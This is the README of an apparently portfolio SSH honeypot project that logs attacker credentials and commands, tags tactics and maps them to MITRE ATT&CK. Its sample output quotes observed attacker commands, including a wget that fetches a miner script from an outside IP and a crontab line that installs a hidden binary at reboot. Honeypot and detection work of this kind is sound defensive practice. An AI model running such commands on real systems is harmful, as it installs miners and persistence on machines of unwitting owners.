# 🍯 SSH Honeypot Monitor

A low-interaction SSH honeypot that captures attacker credentials, post-auth commands, and TTPs. Records sessions, builds attacker profiles, and maps observed behavior to MITRE ATT&CK techniques.

![Python](https://img.shields.io/badge/Python-3.10%2B-blue) ![Honeypot](https://img.shields.io/badge/Topic-Honeypot-orange) ![SOC](https://img.shields.io/badge/Topic-SOC-blue)

---

## Features

- **Fake SSH server** (via paramiko) — advertises as OpenSSH, accepts connections on any port
- **Credential capture** — logs every username/password attempt (with SHA256 hash for safe storage)
- **Interactive fake shell** — responds to common commands with realistic fake output to keep attackers engaged longer
- **TTP auto-tagging** — automatically tags sessions based on commands: `recon`, `persistence`, `defense_evasion`, `cryptomining`, `lateral_scanning`, `destructive`
- **Attacker profiling** — aggregates all sessions per IP into attacker profiles
- **Slow-down mechanism** — delays auth responses to slow brute-force attempts
- **Demo mode** — runs without a real listener for safe testing and portfolio demos
- **JSON export** — full session logs for further analysis

---

## Project Structure

```
04_honeypot_monitor/
├── honeypot.py       # Honeypot server, session logger, attacker profiler
├── requirements.txt  # paramiko (optional, needed for real listener)
└── README.md
```

---

## Usage

```bash
# Demo mode (no real listener, simulates 10 attacker sessions)
python honeypot.py --demo

# Real honeypot listener on port 2222
pip install paramiko
python honeypot.py --listen --port 2222

# Export sessions
python honeypot.py --demo --json sessions.json
```

---

## Sample Output

```
🍯 Honeypot Monitor — Demo Mode
   Simulating 10 attacker sessions...

  🟡 Session HP-140234567 from 45.12.34.56 — 8 auth attempts, 3 commands, tags: ['recon', 'download_tool']
  🔴 Session HP-140234890 from 45.78.90.12 — 15 auth attempts, 6 commands, tags: ['persistence', 'cryptomining']

════════════════════════════════════════════════════════════════════
  HONEYPOT SESSION REPORT
════════════════════════════════════════════════════════════════════

  Top 10 Attempted Credentials:
  User            Password              Count
  ─────────────────────────────────────────────
  root            root                     12
  admin           admin                     9
  root            123456                    7
  ubuntu          ubuntu                    5

  Top Commands Observed:
    8x  wget http://185.220.101.47/miner.sh -O /tmp/.x && chmod +x /tmp/.x
    6x  crontab -l; (crontab -l; echo '@reboot /tmp/.hidden &') | crontab -
    5x  uname -a

  TTP Tags Observed:
  🔴 cryptomining              4x
  🔴 persistence               3x
  🟡 recon                     8x
  🟡 defense_evasion           2x
```

---

## MITRE ATT&CK Mapping

| Observed Behavior | MITRE Technique |
|---|---|
| Credential brute-force | T1110 - Brute Force |
| `wget`/`curl` for payload | T1105 - Ingress Tool Transfer |
| `crontab` persistence | T1053.003 - Scheduled Task/Job: Cron |
| `history -c` | T1070.003 - Indicator Removal: Clear Command History |
| `/etc/passwd` read | T1003 - OS Credential Dumping |
| Cryptominer deployment | T1496 - Resource Hijacking |
| `nmap`/`masscan` | T1046 - Network Service Discovery |

---

## Skills Demonstrated

| Skill | Where |
|---|---|
| Honeypot design and deployment | `FakeSSHServer`, `handle_session()` |
| Attacker TTP identification | `_tag_command()`, `MITRE` mappings |
| Credential harvesting analysis | `top_credentials`, session logs |
| Fake environment interaction | `FAKE_RESPONSES` dict |
| Attacker profiling | `AttackerProfile` class |
| Deception-based security | Overall honeypot design |

---

## ⚠ Deployment Note

Only deploy the real listener on systems you own or have explicit permission to use for honeypot purposes. Do not deploy on shared or production infrastructure. Honeypot IPs should be isolated from real assets.
